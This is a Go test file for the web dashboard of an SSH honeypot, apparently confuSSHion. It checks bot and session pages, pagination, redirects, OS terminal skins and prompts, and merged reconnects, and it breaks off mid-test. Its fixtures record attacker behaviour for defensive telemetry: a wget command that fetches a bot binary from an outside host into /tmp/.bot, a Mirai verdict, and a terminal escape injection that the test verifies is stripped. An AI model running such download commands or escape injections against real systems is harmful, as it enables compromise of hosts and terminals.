package web

import (
	"bytes"
	"compress/gzip"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
	"time"

	"github.com/tstromberg/confuSSHion/pkg/atomdrift"
	"github.com/tstromberg/confuSSHion/pkg/ingest"
	"github.com/tstromberg/confuSSHion/pkg/master/progress"
	"github.com/tstromberg/confuSSHion/pkg/master/store"
)

func TestBotProgressLinksToSessionTranscript(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		if closeErr := st.Close(); closeErr != nil {
			t.Errorf("close store: %v", closeErr)
		}
	})
	now := time.Now().UTC().Add(-time.Minute).Truncate(time.Second)
	id, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor: "progress-ui", SID: "progress-ui", AuthMethod: "password", RemoteIP: "198.51.100.1", User: "root", StartTime: now, EndTime: now.Add(time.Second),
		Events: []ingest.Event{{Kind: "cmd", Input: "systemd-detect-virt", TS: now, ExitCode: 0}},
	})
	if err != nil {
		t.Fatal(err)
	}
	pending, err := st.ListPendingProgress(ctx, 1, 0)
	if err != nil || len(pending) != 1 {
		t.Fatalf("pending: %+v, %v", pending, err)
	}
	claims := progress.Claims{Flags: []progress.Flag{{Label: "environment_checks", Evidence: []progress.Evidence{{Kind: "event", Index: 0}}}}}
	if ok, err := st.SaveSessionProgress(ctx, id, pending[0].Revision, claims); err != nil || !ok {
		t.Fatalf("save progress: %v, %v", ok, err)
	}
	srv, err := New(Config{Store: st})
	if err != nil {
		t.Fatal(err)
	}
	for path, wants := range map[string][]string{
		"/bots":    {"progress ≥", `href="/s/` + id + `"`, "1/10"},
		"/s/" + id: {"198.51.100.1", "systemd-detect-virt"},
	} {
		r := httptest.NewRecorder()
		srv.Handler().ServeHTTP(r, httptest.NewRequest(http.MethodGet, path, http.NoBody))
		if r.Code != http.StatusOK {
			t.Fatalf("GET %s: %d", path, r.Code)
		}
		for _, want := range wants {
			if !strings.Contains(r.Body.String(), want) {
				t.Errorf("GET %s missing %q", path, want)
			}
		}
		for _, unwanted := range []string{`id="progress"`, "#progress-evidence-", "Supporting events", "Environment checks", "≥1/10"} {
			if path != "/bots" && strings.Contains(r.Body.String(), unwanted) {
				t.Errorf("GET %s unexpectedly displays progress details %q", path, unwanted)
			}
		}
	}
}

func TestLoginOnlyProgressZeroIsVisible(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		if closeErr := st.Close(); closeErr != nil {
			t.Errorf("close store: %v", closeErr)
		}
	})
	now := time.Now().UTC().Add(-time.Minute)
	id, _, err := st.IngestSession(ctx, &ingest.SessionBundle{Sensor: "zero", SID: "zero", User: "root", AuthMethod: "password", StartTime: now, EndTime: now.Add(time.Second)})
	if err != nil {
		t.Fatal(err)
	}
	pending, err := st.ListPendingProgress(ctx, 1, 0)
	if err != nil || len(pending) != 1 {
		t.Fatalf("pending = %+v, %v", pending, err)
	}
	if ok, err := st.SaveSessionProgress(ctx, id, pending[0].Revision, progress.Claims{}); err != nil || !ok {
		t.Fatalf("save = %v, %v", ok, err)
	}
	srv, err := New(Config{Store: st})
	if err != nil {
		t.Fatal(err)
	}
	r := httptest.NewRecorder()
	srv.Handler().ServeHTTP(r, httptest.NewRequest(http.MethodGet, "/bots", http.NoBody))
	if r.Code != http.StatusOK || !strings.Contains(r.Body.String(), ">0/10</a>") {
		t.Fatalf("login-only assessment was hidden: %d %s", r.Code, r.Body.String())
	}
}

func TestBotsPaginationAndDroppedFiles(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() {
		if closeErr := st.Close(); closeErr != nil {
			t.Errorf("close store: %v", closeErr)
		}
	})
	now := time.Now().UTC().Truncate(time.Second)
	const sha = "abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789"
	const readSHA = "1234567890abcdef1234567890abcdef1234567890abcdef1234567890abcdef"
	for i, cmd := range []string{"uname -a", "cat /proc/cpuinfo", "whoami"} {
		bundle := &ingest.SessionBundle{
			SID: []string{"page-a", "page-b", "page-c"}[i], Sensor: "page-test",
			OS: "Example OS", Hostname: "example-host", AuthMethod: "password",
			RemoteIP: []string{"203.0.113.1", "203.0.113.2", "203.0.113.3"}[i], StartTime: now.Add(time.Duration(i) * time.Minute),
			EndTime: now.Add(time.Duration(i)*time.Minute + time.Second),
			Events:  []ingest.Event{{Kind: "cmd", Input: cmd, TS: now}},
		}
		if i == 2 {
			bundle.Samples = []ingest.Sample{
				{SHA256: sha, Size: 100, Op: "write", Path: "/tmp/drop", TS: now},
				{SHA256: sha, Size: 100, Op: "write", Path: "/tmp/drop", TS: now},
				{SHA256: readSHA, Size: 100, Op: "read", Path: "/tmp/read", TS: now},
			}
		}
		if _, _, err := st.IngestSession(ctx, bundle); err != nil {
			t.Fatal(err)
		}
	}
	srv, err := New(Config{Store: st})
	if err != nil {
		t.Fatal(err)
	}
	get := func(path string) string {
		t.Helper()
		r := httptest.NewRecorder()
		srv.Handler().ServeHTTP(r, httptest.NewRequest(http.MethodGet, path, http.NoBody))
		if r.Code != http.StatusOK {
			t.Fatalf("GET %s: %d", path, r.Code)
		}
		return r.Body.String()
	}
	first := get("/bots?sort=newest&limit=1")
	defaultPage := get("/bots?limit=1")
	if !strings.Contains(defaultPage, `<div class="gallery">`) || !strings.Contains(defaultPage, `</span>whoami</div>`) || !strings.Contains(defaultPage, `href="/bots?sort=newest" aria-current="true"`) {
		t.Error("default bots page should render gallery cards with the newest personality and select newest")
	}
	if !strings.Contains(first, `</span>whoami</div>`) {
		t.Error("first page is missing the bot's terminal command preview")
	}
	if !strings.Contains(first, "ssh ·") || !strings.Contains(first, `class="drop-badge drop-1"`) {
		t.Error("bot protocol or dropped file badge missing")
	}
	if !strings.Contains(first, `/file/`+sha) || strings.Count(first, `/file/`+sha) != 1 || strings.Contains(first, `/file/`+readSHA) || strings.Contains(first, "Example OS") {
		t.Errorf("first page has incorrect dropped files or OS list: %s", first)
	}
	if !strings.Contains(first, `limit=1&amp;offset=1&amp;sort=newest`) {
		t.Errorf("next link does not preserve sort and limit: %s", first)
	}
	second := get("/bots?sort=newest&limit=1&offset=1")
	if strings.Contains(second, `/file/`+sha) || !strings.Contains(second, "page 2") || !strings.Contains(second, `limit=1&amp;sort=newest`) || !strings.Contains(second, `offset=2`) {
		t.Errorf("second page did not advance or provide navigation: %s", second)
	}
	telnetOnly := get("/bots?proto=telnet")
	if !strings.Contains(telnetOnly, "No bots yet.") || !strings.Contains(telnetOnly, `href="/bots?sort=newest&amp;proto=telnet" aria-current="true"`) {
		t.Errorf("proto=telnet filter should show empty state and mark telnet active: %s", telnetOnly)
	}
}

func TestMasterWebEndToEnd(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	srv, err := New(Config{
		Store:     st,
		Tokens:    map[string]string{"tok-solaris": "sensor-sol"},
		PublicURL: "https://bots.atomdrift.org",
	})
	if err != nil {
		t.Fatalf("new server: %v", err)
	}
	h := srv.Handler()

	// Unauthorized ingest must be rejected.
	unauthReq := httptest.NewRequest(http.MethodPost, "/api/v1/ingest/session", strings.NewReader(`{}`))
	unauthRec := httptest.NewRecorder()
	h.ServeHTTP(unauthRec, unauthReq)
	if unauthRec.Code != http.StatusUnauthorized {
		t.Fatalf("expected 401 for unauthenticated ingest, got %d", unauthRec.Code)
	}

	// Authorized gzipped session upload.
	const sampleSHA = "abcdef0123456789abcdef0123456789abcdef0123456789abcdef0123456789"
	now := time.Now().UTC().Truncate(time.Second)
	bundle := ingest.SessionBundle{
		SID:           "deadbeef1234",
		Env:           "solaris11",
		Hostname:      "sparky-t4",
		OS:            "Oracle Solaris 11.2",
		Arch:          "sparc64",
		User:          "root",
		AuthMethod:    "password",
		Password:      "123456",
		ClientVersion: "SSH-2.0-libssh2_1.8.0",
		RemoteAddr:    "203.0.113.42:50000",
		RemoteIP:      "203.0.113.42",
		LocalAddr:     "10.0.0.1:22",
		StartTime:     now,
		EndTime:       now.Add(5 * time.Second),
		Events: []ingest.Event{
			{TS: now, Kind: "login", Output: "Oracle Corporation SunOS 5.11\n"},
			{TS: now.Add(time.Second), Kind: "cmd", Input: "apt-get update", Output: "\x1b]0;evil\x07-bash: apt-get: command not found\n", ExitCode: 127},
		},
		Samples: []ingest.Sample{
			{
				TS:       now.Add(2 * time.Second),
				SHA256:   sampleSHA,
				Size:     98304,
				FileType: "ELF 64-bit x86_64",
				Op:       "write",
				Path:     "/tmp/.bot",
				Command:  "wget http://198.51.100.3/bot -O /tmp/.bot",
				Verdict:  `{"status":"analyzed","severity":"hostile","reason":"Mirai variant","findings":[{"id":"net/raw-socket","desc":"Opens raw sockets for SYN flood","crit":5}]}`,
			},
		},
	}
	var gz bytes.Buffer
	gzw := gzip.NewWriter(&gz)
	if err := json.NewEncoder(gzw).Encode(&bundle); err != nil {
		t.Fatalf("encode bundle: %v", err)
	}
	if err := gzw.Close(); err != nil {
		t.Fatalf("close gzip: %v", err)
	}
	req := httptest.NewRequest(http.MethodPost, "/api/v1/ingest/session", &gz)
	req.Header.Set("Authorization", "Bearer tok-solaris")
	req.Header.Set("Content-Encoding", "gzip")
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, req)
	if rec.Code != http.StatusAccepted {
		t.Fatalf("expected 202, got %d: %s", rec.Code, rec.Body.String())
	}
	var resp struct {
		ID              string `json:"id"`
		PersonalityHash string `json:"personality_hash"`
		NewSpecies      bool   `json:"new_species"`
	}
	if err := json.Unmarshal(rec.Body.Bytes(), &resp); err != nil {
		t.Fatalf("decode ingest response: %v", err)
	}
	if resp.ID == "" || resp.PersonalityHash == "" || !resp.NewSpecies {
		t.Fatalf("unexpected ingest response: %+v", resp)
	}

	// Verify all showcase routes render cleanly.
	routes := []struct {
		path    string
		wantCT  string
		contain string
	}{
		{"/", "text/html", "sparky-t4"},
		{"/", "text/html", `<span class="drop-badge drop-1" title="1 file dropped">1</span>`},
		{"/s/" + resp.ID, "text/html", `data-os-term="solaris"`},
		{"/s/" + resp.ID, "text/html", "dtterm — sparky-t4"},
		{"/s/" + resp.ID, "text/html", "apt-get update"},
		{"/s/" + resp.ID, "text/html", "ELF 64-bit x86_64"},
		{"/s/" + resp.ID, "text/html", "https://sha256.is/" + sampleSHA},
		{"/s/" + resp.ID, "text/html", "dropped 1×"},
		{"/s/" + resp.ID, "text/html", "credential tried"},
		{"/s/" + resp.ID + ".txt", "text/plain", "ATOMDRIFT BOT BLOTTER"},
		{"/s/" + resp.ID + ".cast", "application/x-asciicast", `"version":2`},
		{"/s/" + resp.ID + "/card.svg", "image/svg+xml", "<svg"},
		{"/bots", "text/html", resp.PersonalityHash},
		{"/bot/" + resp.PersonalityHash, "text/html", "<h2>PLAYBOOK</h2>"},
		{"/ip/203.0.113.42", "text/html", "<h2>PERSONAS</h2>"},
		{"/hosts", "text/html", "/host/sparky-t4/solaris11"},
		{"/host/sparky-t4", "text/html", "<h2>DOSSIER</h2>"},
		{"/host/sparky-t4/solaris11", "text/html", "<h2>FILES</h2>"},
		{"/host/sensor-sol/sparky-t4/solaris11", "text/html", "/file/" + sampleSHA},
		{"/sessions?password=123456&q=apt-get", "text/html", "203.0.113.42"},
		{"/stats", "text/html", "MOST OPTIMISTIC CREDENTIALS"},
		{"/stats.txt", "text/plain", "BOT SHAME TELEMETRY"},
		{"/stats", "text/html", `id="shame"`},
		{"/files", "text/html", "dropped by bots"},
		{"/files?verdict=hostile&q=x86_64", "text/html", "/file/" + sampleSHA},
		{"/file/" + sampleSHA, "text/html", "net/raw-socket"},
		{"/file/" + sampleSHA, "text/html", "Mirai variant"},
		{"/file/" + sampleSHA, "text/html", "https://sha256.is/" + sampleSHA},
		{"/live", "text/html", `id="live-scanner"`},
		{"/robots.txt", "text/plain", "cousins"},
		{"/static/style.css", "text/css", "--accent"},
		{"/static/app.js", "javascript", "EventSource"},
	}

	for _, tc := range routes {
		r := httptest.NewRequest(http.MethodGet, tc.path, http.NoBody)
		w := httptest.NewRecorder()
		h.ServeHTTP(w, r)
		if w.Code != http.StatusOK {
			t.Errorf("GET %s: status=%d body=%s", tc.path, w.Code, w.Body.String())
			continue
		}
		if ct := w.Header().Get("Content-Type"); !strings.Contains(ct, tc.wantCT) {
			t.Errorf("GET %s: content-type=%q want contains %q", tc.path, ct, tc.wantCT)
		}
		body := w.Body.String()
		if !strings.Contains(body, tc.contain) {
			t.Errorf("GET %s: body missing %q", tc.path, tc.contain)
		}
		// Ensure dangerous OSC escape sequence was stripped from rendered output.
		if strings.Contains(body, "\x1b]0;evil") {
			t.Errorf("GET %s: raw ANSI OSC leaked into output", tc.path)
		}
	}

	// The file list has only dropped files (hash + dropped path), not individual event rows.
	filesW := httptest.NewRecorder()
	h.ServeHTTP(filesW, httptest.NewRequest(http.MethodGet, "/files?shape=none", http.NoBody))
	filesBody := filesW.Body.String()
	if !strings.Contains(filesBody, "<code>/tmp/.bot</code>") {
		t.Errorf("GET /files missing dropped path /tmp/.bot")
	}
	if strings.Contains(filesBody, "write /tmp/.bot") || strings.Contains(filesBody, "· <a href=\"/s/") {
		t.Errorf("GET /files should not render per-event ref rows:\n%s", filesBody)
	}

	// Retired URLs redirect permanently; OS Diff is gone.
	for _, tc := range []struct{ path, want string }{
		{"/samples?verdict=hostile", "/files?verdict=hostile"},
		{"/sample/" + sampleSHA, "/file/" + sampleSHA},
		{"/awards", "/stats#shame"},
	} {
		w := httptest.NewRecorder()
		h.ServeHTTP(w, httptest.NewRequest(http.MethodGet, tc.path, http.NoBody))
		if w.Code != http.StatusMovedPermanently || w.Header().Get("Location") != tc.want {
			t.Errorf("GET %s => %d Location=%q, want 301 to %q", tc.path, w.Code, w.Header().Get("Location"), tc.want)
		}
	}
	w := httptest.NewRecorder()
	h.ServeHTTP(w, httptest.NewRequest(http.MethodGet, "/diff", http.NoBody))
	if w.Code != http.StatusNotFound {
		t.Errorf("GET /diff => %d, want 404", w.Code)
	}

	// Custom 404 check.
	r404 := httptest.NewRequest(http.MethodGet, "/nonexistent-path", http.NoBody)
	w404 := httptest.NewRecorder()
	h.ServeHTTP(w404, r404)
	if w404.Code != http.StatusNotFound || !strings.Contains(w404.Body.String(), "exit 127") {
		t.Errorf("expected custom 404 with exit 127, got %d: %s", w404.Code, w404.Body.String())
	}
}

func TestSessionsPaginationPreservesFilters(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC().Truncate(time.Second)
	for i, tc := range []struct {
		sid string
		ip  string
	}{
		{"pg-1", "203.0.113.7"},
		{"pg-2", "203.0.113.8"},
		{"pg-3", "203.0.113.9"},
	} {
		_, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
			Sensor:    "s1",
			SID:       tc.sid,
			Env:       "solaris11",
			Hostname:  "sparky-t4",
			OS:        "Oracle Solaris 11.2",
			Arch:      "sparc64",
			User:      "root",
			Password:  "hunter2",
			RemoteIP:  tc.ip,
			StartTime: now.Add(time.Duration(i) * time.Minute),
			EndTime:   now.Add(time.Duration(i)*time.Minute + time.Second),
		})
		if err != nil {
			t.Fatalf("ingest %s: %v", tc.sid, err)
		}
	}

	srv, err := New(Config{Store: st})
	if err != nil {
		t.Fatalf("new server: %v", err)
	}
	h := srv.Handler()

	// Page 1 (limit=2): must show Next link preserving password=hunter2 and offset=2, no Prev link.
	w1 := httptest.NewRecorder()
	h.ServeHTTP(w1, httptest.NewRequest(http.MethodGet, "/sessions?password=hunter2&repeats=1&limit=2", http.NoBody))
	if w1.Code != http.StatusOK {
		t.Fatalf("page 1 status %d", w1.Code)
	}
	b1 := w1.Body.String()
	if !strings.Contains(b1, "offset=2") || !strings.Contains(b1, "password=hunter2") {
		t.Fatalf("expected page 1 next link with offset=2 & password=hunter2, got:\n%s", b1)
	}

	// Page 2 (offset=2, limit=2): must show Prev link without offset, and no Next link (only 1 remaining row).
	w2 := httptest.NewRecorder()
	h.ServeHTTP(w2, httptest.NewRequest(http.MethodGet, "/sessions?password=hunter2&repeats=1&limit=2&offset=2", http.NoBody))
	if w2.Code != http.StatusOK {
		t.Fatalf("page 2 status %d", w2.Code)
	}
	b2 := w2.Body.String()
	if !strings.Contains(b2, "page 2") || !strings.Contains(b2, "prev") || strings.Contains(b2, "offset=4") {
		t.Fatalf("unexpected page 2 pagination output:\n%s", b2)
	}
}

func TestAllPersonalitiesHaveAuthenticThemes(t *testing.T) {
	cssBytes, err := assetsFS.ReadFile("static/style.css")
	if err != nil {
		t.Fatalf("read embedded style.css: %v", err)
	}
	css := string(cssBytes)

	cases := []struct {
		env      string
		osName   string
		wantSkin string
	}{
		{"solaris11", "Oracle Solaris 11.2 SPARC", "solaris"},
		{"aix", "IBM AIX 7.3 TL2 (POWER9 LPAR)", "aix"},
		{"hpux", "HP-UX 11iv3", "hpux"},
		{"irix", "SGI IRIX 6.5", "irix"},
		{"ultrix", "DEC ULTRIX 4.5", "ultrix"},
		{"arcaos", "ArcaOS 5.1.2", "os2"},
		{"openvms", "VSI OpenVMS V9.2 x86_64", "vms"},
		{"unicos", "Cray UNICOS 10.0.0.5 (CRAY J916/8-1024)", "unicos"},
		{"zos", "IBM z/OS 3.1 (z16 LPAR, z/OS UNIX System Services)", "zos"},
		{"os400", "IBM i 7.5 (Power10 9105-41B, PASE)", "os400"},
		{"multics", "Multics MR12.8 (DPS8M)", "multics"},
		{"nextstep", "NeXTSTEP 3.3", "nextstep"},
		{"rhapsody", "Rhapsody DR2 5.1 Intel", "rhapsody"},
		{"macos", "macOS Monterey 12.7.6", "macos"},
		{"plan9", "Plan 9 from Bell Labs (9front amd64)", "plan9"},
		{"inferno", "Inferno Fourth Edition (hosted emu, Debian 13 amd64)", "inferno"},
		{"haiku", "Haiku R1/beta5 x86_64", "haiku"},
		{"beos", "BeOS 5.0.3", "beos"},
		{"windows11", "Microsoft Windows 11 Pro (x64, RTX 4090)", "windows"},
		{"windows-xp", "Microsoft Windows XP Professional SP3 (x86, Apache 2.2)", "winxp"},
		{"windows-311", "Microsoft Windows for Workgroups 3.11 (i486, WinHTTPD 1.4)", "win9x"},
		{"windows", "Microsoft Windows NT", "winnt"},
		{"freebsd-amd64", "FreeBSD 15.1-RELEASE amd64", "freebsd"},
		{"openbsd-arm64", "OpenBSD 8.0 arm64", "openbsd"},
		{"netbsd-vax", "NetBSD 10.1/vax (VAXstation 4000/90)", "netbsd"},
		{"hurd", "GNU/Hurd 0.9", "hurd"},
		{"debian-riscv", "Debian GNU/Linux 13 (trixie) riscv64", "debian"},
		{"ubuntu-amd64", "Ubuntu 24.04.5 LTS x86_64", "ubuntu"},
		{"fedora", "Fedora Linux 42 (Server Edition) x86_64", "fedora"},
		{"openeuler-loongarch", "openEuler 24.03 (LTS) loongarch64", "openeuler"},
		{"rhel", "Red Hat Enterprise Linux 9", "rhel"},
		{"gentoo", "Gentoo Linux", "gentoo"},
		{"wolfi", "Wolfi Linux", "wolfi"},
		{"openwrt", "OpenWrt 24.10.1 mipsel (Dropbear + BusyBox)", "openwrt"},
		{"hisilicon-dvr", "HiLinux (HiSilicon Hi3520D ARMv7 DVR)", "hisilicon"},
		{"netlink-gpon", "Netlink GPON Router (Realtek MIPS Linux 3.18)", "netlink"},
	}

	seenSkins := make(map[string]bool, len(cases))
	for _, tc := range cases {
		got := osTermTheme(tc.env, tc.osName)
		if got != tc.wantSkin {
			t.Errorf("osTermTheme(%q, %q) = %q, want %q", tc.env, tc.osName, got, tc.wantSkin)
		}
		seenSkins[got] = true
		if _, ok := osThemeCatalog[got]; !ok {
			t.Errorf("skin %q missing from osThemeCatalog", got)
		}
		if title := osTermTitle(tc.env, tc.osName, "root", "testbox"); title == "" {
			t.Errorf("skin %q produced empty osTermTitle", got)
		}
		if label := osTermLabel(tc.env, tc.osName); label == "" || label == "Linux Terminal" {
			t.Errorf("skin %q missing dedicated osTermLabel (got %q)", got, label)
		}
		selector := `[data-os-term="` + got + `"]`
		if !strings.Contains(css, selector) {
			t.Errorf("embedded style.css missing CSS rules for %s", selector)
		}
	}
	if len(seenSkins) != len(cases) {
		t.Errorf("expected %d distinct OS terminal skins, got %d", len(cases), len(seenSkins))
	}

	// Verify authentic OS-specific prompts.
	if p := osPromptFor("windows11", "Windows 11", "ops", "winbox"); p != `C:\Users\ops>` { // cmd.exe, as the persona
		t.Errorf("windows11 prompt = %q", p)
	}
	if p := osPromptFor("windows-server-2022", "Microsoft Windows Server 2022 Standard (x64, IIS 10.0)", "Administrator", "APP-SRV01"); p != `C:\Users\Administrator>` {
		t.Errorf("windows-server-2022 prompt = %q", p)
	}
	if p := osPromptFor("windows-server-2025", "Microsoft Windows Server 2025 Datacenter (x64, IIS 10.0, L40S)", "Administrator", "WEB-DC02"); p != `C:\Users\Administrator>` {
		t.Errorf("windows-server-2025 prompt = %q", p)
	}
	if p := osPromptFor("windows-xp", "Microsoft Windows XP Professional SP3 (x86, Apache 2.2)", "Administrator", "OFFICE-XP01"); p != `C:\Documents and Settings\Administrator>` {
		t.Errorf("winxp prompt = %q", p)
	}
	if p := osPromptFor("windows", "Microsoft Windows NT", "Administrator", "nt4"); p != `C:\WINNT\system32> ` {
		t.Errorf("winnt prompt = %q", p)
	}
	if p := osPromptFor("windows-nt-351", "Microsoft Windows NT Server 3.51 SP5 (i686, IIS 1.0)", "Administrator", "NT351-SRV01"); p != `C:\WINNT35\system32> ` {
		t.Errorf("nt351 prompt = %q", p)
	}
	if p := osPromptFor("windows-311", "Microsoft Windows for Workgroups 3.11 (i486, WinHTTPD 1.4)", "user", "WORKGRP-486"); p != `C:\WINDOWS>` {
		t.Errorf("win311 prompt = %q", p)
	}
	if p := osPromptFor("windows-95", "Microsoft Windows 95 OSR2 (i586, PWS 4.0)", "user", "DESKTOP-95"); p != `C:\WINDOWS>` {
		t.Errorf("win95 prompt = %q", p)
	}
	if p := osPromptFor("openvms", "OpenVMS", "SYSTEM", "vax1"); p != "$ " {
		t.Errorf("openvms prompt = %q", p)
	}
	for _, tc := range []struct{ env, osName, user, want string }{
		{"unicos", "Cray UNICOS 10.0.0.5 (CRAY J916/8-1024)", "root", "sn9417# "},
		{"unicos", "Cray UNICOS 10.0.0.5 (CRAY J916/8-1024)", "mrivera", "$ "},
		{"zos", "IBM z/OS 3.1 (z16 LPAR, z/OS UNIX System Services)", "kmorgan", "KMORGAN:/u/kmorgan: >"},
		{"os400", "IBM i 7.5 (Power10 9105-41B, PASE)", "qsecofr", "-bash-5.2# "},
		{"os400", "IBM i 7.5 (Power10 9105-41B, PASE)", "dmueller", "-bash-5.2$ "},
		{"multics", "Multics MR12.8 (DPS8M)", "Hollis", ""},
	} {
		host := "sn9417"
		if p := osPromptFor(tc.env, tc.osName, tc.user, host); p != tc.want {
			t.Errorf("%s prompt for %s = %q, want %q", tc.env, tc.user, p, tc.want)
		}
	}
	if p := osPromptFor("plan9", "Plan 9", "glenda", "cpu9"); p != "cpu9% " {
		t.Errorf("plan9 prompt = %q", p)
	}
	if p := osPromptFor("haiku", "Haiku", "user", "shredder"); p != "~> " {
		t.Errorf("haiku prompt = %q", p)
	}
	if p := osPromptFor("inferno", "Inferno Fourth Edition", "inferno", "virgil"); p != "; " {
		t.Errorf("inferno prompt = %q", p)
	}
	// Prompts match what each persona's shell prints in the home directory.
	for _, tc := range []struct{ env, osName, want string }{
		{"almalinux-ua", "AlmaLinux 9.9 (Chartreuse Bobcat) x86_64", "[root@bsd1 ~]# "},
		{"fedora", "Fedora Linux 42 (Server Edition) x86_64", "[root@bsd1 ~]# "},
		{"openeuler-loongarch", "openEuler 24.03 (LTS) loongarch64", "[root@bsd1 ~]# "},
		{"aix", "IBM AIX 7.3 TL2 (POWER9 LPAR)", "[root@bsd1]:/# "},
		{"ultrix", "DEC ULTRIX V4.5 RISC (DECstation 5000/240)", "bsd1# "},
		{"unixware", "SCO UnixWare 7.1.4 (SVR5 i386)", "bsd1# "},
		{"arcaos", "ArcaOS 5.1.2", `[C:\root]`},
		{"wolfi", "Wolfi (glibc 2.44, BusyBox 1.38.0) x86_64", "bsd1:~# "},
		{"freebsd-amd64", "FreeBSD 15.1-RELEASE amd64", "root@bsd1:~ # "},
		{"dragonflybsd", "DragonFly BSD 6.4.0-RELEASE x86_64", "root@bsd1:~ # "},
		{"openbsd-arm64", "OpenBSD 8.0 arm64", "bsd1# "},
		{"netbsd-vax", "NetBSD 10.1/vax (VAXstation 4000/90)", "bsd1# "},
	} {
		if p := osPromptFor(tc.env, tc.osName, "root", "bsd1"); p != tc.want {
			t.Errorf("%s prompt = %q, want %q", tc.env, p, tc.want)
		}
	}
	// The router's BusyBox ash prompt is its cwd; root's home is /root.
	if p := osPromptFor("netlink-gpon", "Netlink GPON Router", "admin", "gpon"); p != "/root # " {
		t.Errorf("netlink prompt = %q", p)
	}
	if p := osPromptFor("redstar", "Red Star OS 3.0 Server", "pi", "kaesong-srv01"); p != "[pi@kaesong-srv01 ~]$ " {
		t.Errorf("redstar prompt = %q", p)
	}

	// Verify dedicated ArcaOS (OS/2 PM) and Inferno (wm/sh Tk) window families.
	if fam := osTermFamily("os2"); fam != "os2" {
		t.Errorf("osTermFamily(os2) = %q, want os2", fam)
	}
	if fam := osTermFamily("inferno"); fam != "inferno" {
		t.Errorf("osTermFamily(inferno) = %q, want inferno", fam)
	}
	for _, selector := range []string{".term-os2", ".term-inferno"} {
		if !strings.Contains(css, selector) {
			t.Errorf("embedded style.css missing dedicated family rules for %s", selector)
		}
	}
	os2Term := newTerm("arcaos", "ArcaOS 5.1.2", "root", "warpgw01", false)
	if os2Term.Family != "os2" || !strings.Contains(os2Term.Menu, "Window List") || !strings.Contains(os2Term.MenuRight, "HELP") {
		t.Errorf("unexpected ArcaOS termView: %+v", os2Term)
	}
	infTerm := newTerm("inferno", "Inferno Fourth Edition", "inferno", "virgil", false)
	if infTerm.Family != "inferno" || infTerm.Menu != "" {
		t.Errorf("unexpected Inferno termView: %+v", infTerm)
	}
}

func TestSupersessionWebRenderingAndLegacyRedirect(t *testing.T) {
	ctx := context.Background()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("open store: %v", err)
	}
	t.Cleanup(func() {
		if err := st.Close(); err != nil {
			t.Errorf("close store: %v", err)
		}
	})

	now := time.Now().UTC().Truncate(time.Second)
	id1, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "s-ubu",
		SID:           "ss-1",
		Env:           "ubuntu-amd64",
		Hostname:      "ml-node-01",
		OS:            "Ubuntu 24.04.5 LTS x86_64",
		Arch:          "x86_64",
		User:          "root",
		AuthMethod:    "password",
		Password:      "gpu123",
		ClientVersion: "SSH-2.0-Go",
		RemoteAddr:    "203.0.113.50:40001",
		RemoteIP:      "203.0.113.50",
		StartTime:     now,
		EndTime:       now.Add(2 * time.Second),
		Events: []ingest.Event{
			{TS: now, Kind: "exec", Input: "uname -m", Output: "x86_64\n"},
		},
	})
	if err != nil {
		t.Fatalf("ingest ss-1: %v", err)
	}
	id2, _, err := st.IngestSession(ctx, &ingest.SessionBundle{
		Sensor:        "s-ubu",
		SID:           "ss-2",
		Env:           "ubuntu-amd64",
		Hostname:      "ml-node-01",
		OS:            "Ubuntu 24.04.5 LTS x86_64",
		Arch:          "x86_64",
		User:          "root",
		AuthMethod:    "password",
		Password:      "gpu123",
		ClientVersion: "SSH-2.0-Go",
		RemoteAddr:    "203.0.113.50:40002",
		RemoteIP:      "203.0.113.50",
		StartTime:     now.Add(30 * time.Second),
		EndTime:       now.Add(33 * time.Second),
		Events: []ingest.Event{
			{TS: now.Add(30 * time.Second), Kind: "exec", Input: "nvidia-smi --query-gpu=name --format=csv,noheader", Output: "NVIDIA GeForce RTX 4090\n"},
		},
	})
	if err != nil || id2 != id1 {
		t.Fatalf("expected ss-2 to merge into %s, got %s err=%v", id1, id2, err)
	}

	srv, err := New(Config{Store: st})
	if err != nil {
		t.Fatalf("new server: %v", err)
	}
	h := srv.Handler()

	// Session detail HTML shows the reconnects and the merged logins table.
	rec := httptest.NewRecorder()
	h.ServeHTTP(rec, httptest.NewRequest(http.MethodGet, "/s/"+id1, http.NoBody))
	if rec.Code != http.StatusOK {
		t.Fatalf("GET /s/%s => %d", id1, rec.Code)
	}
	body := rec.Body.String()
	for _, want := range []string{`title="reconnect #2, `, "── reconnect #2 · ", "Merged SSH Logins (2)", "ss-1", "ss-2"} {
		if !strings.Contains(body, want) {
			t.Errorf("session HTML missing %q", want)
		}
	}

	// Raw .txt export includes login count and reconnect marker.
	recTxt := httptest.NewRecorder()
	h.ServeHTTP(recTxt, httptest.NewRequest(http.MethodGet, "/s/"+id1+".txt", http.NoBody))
	if recTxt.Code != http.StatusOK || !strings.Contains(recTxt.Body.String(), "2 logins") || !strings.Contains(recTxt.Body.String(), "--- reconnect #2") {
		t.Errorf("unexpected .txt dump: status=%d body=%s", recTxt.Code, recTxt.Body.String())
	}

	// Asciicast .cast export includes reconnect marker between merged logins.
	recCast := httptest.NewRecorder()
	h.ServeHTTP(recCast, httptest.NewRequest(http.MethodGet, "/s/"+id1+".cast", http.NoBody))
	if recCast.Code != http.StatusOK || !strings.Contains(recCast.Body.String(), "--- reconnect #2 (") {
